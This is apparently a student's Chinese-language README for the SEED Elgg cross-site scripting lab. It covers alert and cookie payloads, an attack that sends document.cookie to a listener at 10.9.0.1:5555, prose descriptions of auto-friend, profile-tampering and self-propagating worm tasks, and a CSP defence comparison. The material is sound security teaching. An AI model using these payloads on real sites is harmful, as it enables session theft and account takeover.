# Lab 05 — Cross-Site Scripting (XSS 攻击)

> 课程实验 05 · Elgg 社交网络靶场
> 环境：SEED Ubuntu 20.04 虚拟机 + Docker（Elgg + MySQL），Firefox 访问 `http://www.seed-server.com`。

## 实验目标

- 理解反射型/存储型 XSS 的成因与利用方式；
- 在 Elgg 靶场中完成弹窗、Cookie 窃取、自动加好友、篡改资料等攻击；
- 编写一个自传播的 XSS 蠕虫（Samy 蠕虫思路）；
- 使用 CSP（内容安全策略）防御 XSS，并分析不同配置的效果。

## 实验环境

| 组件 | 说明 |
|------|------|
| 虚拟机 | SEED Ubuntu 20.04 |
| 容器 | `elgg-10.9.0.5`（Web）、`mysql-10.9.0.6`（数据库） |
| 靶场 | `http://www.seed-server.com`（Elgg） |
| 浏览器 | Firefox |
| 攻击机监听 | VM 在 Docker 网络中的地址 `10.9.0.1`，用 `nc -lknv 5555` 接收 Cookie |
| 账号 | `samy/seedsamy`、`alice/seedalice`、`boby/seedboby`、`charlie/seedcharlie`、`admin/seedelgg` |

启动方式（在 Labsetup 目录）：

```bash
dcbuild
dcup
dockps
```

## 实验内容与结果

### 任务 1：弹窗

在 samy 的 `Brief description` 中写入：

```html
<script>alert('XSS');</script>
```

保存后访问 samy 的资料页，脚本执行并弹窗。

### 任务 2：弹出 Cookie

```html
<script>alert(document.cookie);</script>
```

资料页弹出当前会话的 Cookie，说明 HttpOnly 未开启时脚本可以读取 Cookie。

### 任务 3：窃取 Cookie

在攻击机上启动监听：

```bash
nc -lknv 5555
```

在资料页植入：

```html
<script>
  new Image().src = "http://10.9.0.1:5555?c=" + encodeURIComponent(document.cookie);
</script>
```

受害者访问资料页后，Cookie 通过 GET 请求送到攻击机。`nc` 收到后做 URL 解码即可还原。

> 注意：`<img>` 载荷在 `nc` 关闭后会一直阻塞页面 `load` 事件，导致后续任务中的 `window.onload` 不触发。做任务 4 前应清空 `Brief description`。

### 任务 4：自动加好友

在 `About me` 的 HTML/Text 模式中植入脚本，向 Elgg 的 friend/add 接口发送请求，使访问者自动把 samy 加为好友。关键点：

- 必须先点右上角 **Edit HTML** 切到 Text 模式，粘贴后直接 Save，中途不要切回可视化编辑器；
- 保存后可用 `Ctrl+U` 查看资料页源码，确认 `<script>` 没有被转义；
- 脚本要等页面 DOM 和 `elgg` 对象加载完成后再执行，通常包在 `window.onload` 中。

### 任务 5：篡改受害者资料

在 `About me` 中植入脚本，修改访问者的 profile 字段（如 description、brief description）。实验中观察到：samy 自己访问自己的页面时，资料也会被改写——如果没有 `if (elgg.session.user.guid != samyGuid)` 判断，蠕虫会把作者本人也当成受害者。

### 任务 6：自传播 XSS 蠕虫

把蠕虫代码本身作为 description 写进受害者资料：

1. 访问 samy 页面的 alice 被感染，其资料页源码中出现蠕虫代码；
2. boby 访问 alice 的页面后被感染；
3. 第二跳感染源不是 samy，证明蠕虫可以自我传播；
4. 蠕虫同时把 samy 加进受害者好友列表。

关键约束：

- 蠕虫代码必须包在 `window.onload` 中，否则页面解析到一半就执行，`elgg` 对象还没加载；
- 蠕虫要能读取自身代码并复制到受害者资料，同时避免覆盖原始毒源；
- 蠕虫要判断当前用户是不是 samy，避免自感染。

### 任务 7：CSP 防御

修改 Apache 配置或 PHP 响应头，对比不同 CSP 配置：

| 测试区块 | 32a（无 CSP） | 32b | 32c |
|----------|---------------|-----|-----|
| area1 内联脚本 | 执行 | 被阻止 | 通过 nonce 放行 |
| area2 内联脚本 | 执行 | 被阻止 | 通过 nonce 放行 |
| area3 内联脚本（无 nonce） | 执行 | 被阻止 | 仍被阻止 |
| area4 外部脚本 | 执行 | 被阻止/放行取决于 `script-src` | 放行 |
| area5/6 `*.example60.com` | 执行 | 需加入 `script-src` | 放行 |

结论：

- `script-src 'self'` 可以阻止内联脚本和未授权外部脚本；
- 需要放行特定外部域时，必须显式加入白名单；
- `nonce` 可以让服务器信任的内联脚本执行，同时阻止攻击者注入的内联脚本；
- area3 没有 nonce，只能靠 `'unsafe-inline'` 放行，但那会使 CSP 形同虚设，因此保持 Failed 是正确结果。

## 关键文件

| 文件 | 对应任务 | 说明 |
|------|----------|------|
| [`code/task1_alert.html`](code/task1_alert.html) | 任务 1 | 弹窗 Payload |
| [`code/task2_show_cookie.html`](code/task2_show_cookie.html) | 任务 2 | 弹出 Cookie |
| [`code/task3_steal_cookie.html`](code/task3_steal_cookie.html) | 任务 3 | 通过 `Image` 把 Cookie 送到攻击机 |
| [`code/task4_add_friend.html`](code/task4_add_friend.html) | 任务 4 | 自动加好友 |
| [`code/task5_modify_profile.html`](code/task5_modify_profile.html) | 任务 5 | 篡改受害者资料 |
| [`code/task5_q3_remove_guard.html`](code/task5_q3_remove_guard.html) | 任务 5 Question 3 | 删除自感染判断后的版本 |
| [`code/task6_self_propagating_worm.html`](code/task6_self_propagating_worm.html) | 任务 6 | 自传播蠕虫（DOM 方式） |
| [`code/task7/apache_csp.conf`](code/task7/apache_csp.conf) | 任务 7.3 | 修改后的 Apache CSP 配置 |
| [`code/task7/phpindex.php`](code/task7/phpindex.php) | 任务 7.4 | 动态生成 CSP 响应头的 PHP |
| [`code/README.txt`](code/README.txt) | — | 原始代码包说明（含账号、guid、使用要点） |
| [`docs/Web_XSS_Elgg.pdf`](docs/Web_XSS_Elgg.pdf) | — | SEED 官方 XSS 实验手册 |
| [`docs/assignment.md`](docs/assignment.md) | — | 课程作业题目与验收要点 |

## 防御与思考

1. **输出编码**：根据上下文对用户输入做 HTML/JS/URL 编码，防止 `<script>` 被当作代码。
2. **CSP**：用 `script-src` 白名单 + `nonce` 限制脚本来源，禁用 `'unsafe-inline'`。
3. **HttpOnly**：给会话 Cookie 加 `HttpOnly`，即使存在 XSS 也无法用 `document.cookie` 读取。
4. **SameSite**：限制跨站请求携带 Cookie，降低 CSRF 与部分 XSS 组合攻击。
5. **输入校验**：对富文本使用白名单净化（如 DOMPurify），不要只做黑名单替换。
6. **最小权限**：社交应用中的“加好友”“改资料”等操作应校验 CSRF token 与用户意图。

## 安全说明

本实验在 SEED Ubuntu 20.04 虚拟机的 Docker 内网中完成，Elgg 靶场与账号均为课程提供的本地环境。所有 Payload 只针对该靶场，未对真实社交网站或第三方用户使用。
